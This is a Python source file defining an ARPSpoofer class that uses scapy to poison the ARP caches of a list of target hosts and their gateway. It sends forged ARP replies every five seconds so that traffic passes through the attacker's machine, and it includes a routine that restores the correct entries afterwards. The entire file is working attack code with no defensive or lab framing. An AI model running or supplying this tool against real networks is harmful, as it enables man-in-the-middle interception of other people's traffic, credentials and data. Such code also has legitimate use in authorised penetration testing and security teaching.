from typing import Dict, List
import threading

from scapy.all import *
from scapy.layers.l2 import *


class ARPSpoofer:
    def __init__(self, targets: List[Dict[str, str]], gateway_ip: str, gateway_mac: str,
                 my_mac: str, stop_event: threading.Event) -> None:
        self.targets = targets
        self.gateway_ip = gateway_ip
        self.gateway_mac = gateway_mac
        self.my_mac = my_mac
        self.stop_event = stop_event

    def spoof(self, target: Dict[str, str]) -> None:
        packet_to_victim = Ether(dst=target["mac"]) / ARP(op=2, pdst=target["ip"], hwdst=target["mac"],
                                                          psrc=self.gateway_ip, hwsrc=self.my_mac)
        packet_to_gateway = Ether(dst=self.gateway_mac) / ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac,
                                                              psrc=target["ip"], hwsrc=self.my_mac)
        sendp(packet_to_victim, verbose=False)
        sendp(packet_to_gateway, verbose=False)

    def spoof_loop(self) -> None:
        while not self.stop_event.is_set():
            for target in self.targets.copy():
                self.spoof(target)
            self.stop_event.wait(5)

    def restore(self, target: Dict[str, str]) -> None:
        packet_to_victim = Ether(dst=target["mac"]) / ARP(op=2, pdst=target["ip"], hwdst=target["mac"],
                                                          psrc=self.gateway_ip, hwsrc=self.gateway_mac)
        packet_to_gateway = Ether(dst=self.gateway_mac) / ARP(op=2, pdst=self.gateway_ip, hwdst=self.gateway_mac,
                                                              psrc=target["ip"], hwsrc=target["mac"])
        print("Restoring arp.....")
        sendp(packet_to_victim, verbose=False)
        sendp(packet_to_gateway, verbose=False)

    def restore_all(self) -> None:
        for target in self.targets.copy():
            self.restore(target)
